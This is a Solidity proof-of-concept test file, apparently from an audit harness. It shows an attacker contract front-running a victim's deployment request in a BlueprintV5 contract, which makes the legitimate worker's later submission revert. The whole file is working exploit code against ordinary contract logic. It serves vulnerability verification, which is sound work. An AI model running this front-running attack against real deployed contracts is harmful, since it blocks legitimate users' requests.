// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract AttackerContract_397_L11_r1 {
    BlueprintV5 public bp;
    constructor(BlueprintV5 _bp) { bp = _bp; }
    function attack(bytes32 projectId, bytes32 requestID) external {
        bp.submitDeploymentRequest(projectId, requestID);
    }
    receive() external payable {
        // reentrancy probe: no external call occurs during submitDeploymentRequest
    }
}

contract Exploit_397_L11_r1 is ExhibitHarness {
    AttackerContract_397_L11_r1 attacker;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address worker = address(0xCAFE);
        _victim(victim);

        attacker = new AttackerContract_397_L11_r1(blueprint);
        _attacker(address(attacker));

        bytes32 p1 = keccak256("p1");
        bytes32 p2 = keccak256("p2");
        vm.startPrank(victim);
        bytes32 r1 = blueprint.createProjectIDAndDeploymentRequest(p1, "proposal1", "url");
        bytes32 r2 = blueprint.createProjectIDAndDeploymentRequest(p2, "proposal2", "url");
        vm.stopPrank();

        bytes memory data1 = abi.encodeWithSelector(BlueprintV5.submitDeploymentRequest.selector, p1, r1);
        vm.prank(worker);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), data1);
        assertTrue(okBefore, "probe before failed");

        attacker.attack(p2, r2);

        bytes memory data2 = abi.encodeWithSelector(BlueprintV5.submitDeploymentRequest.selector, p2, r2);
        vm.prank(worker);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), data2);
        assertFalse(okAfter, "probe after should revert");
    }
}
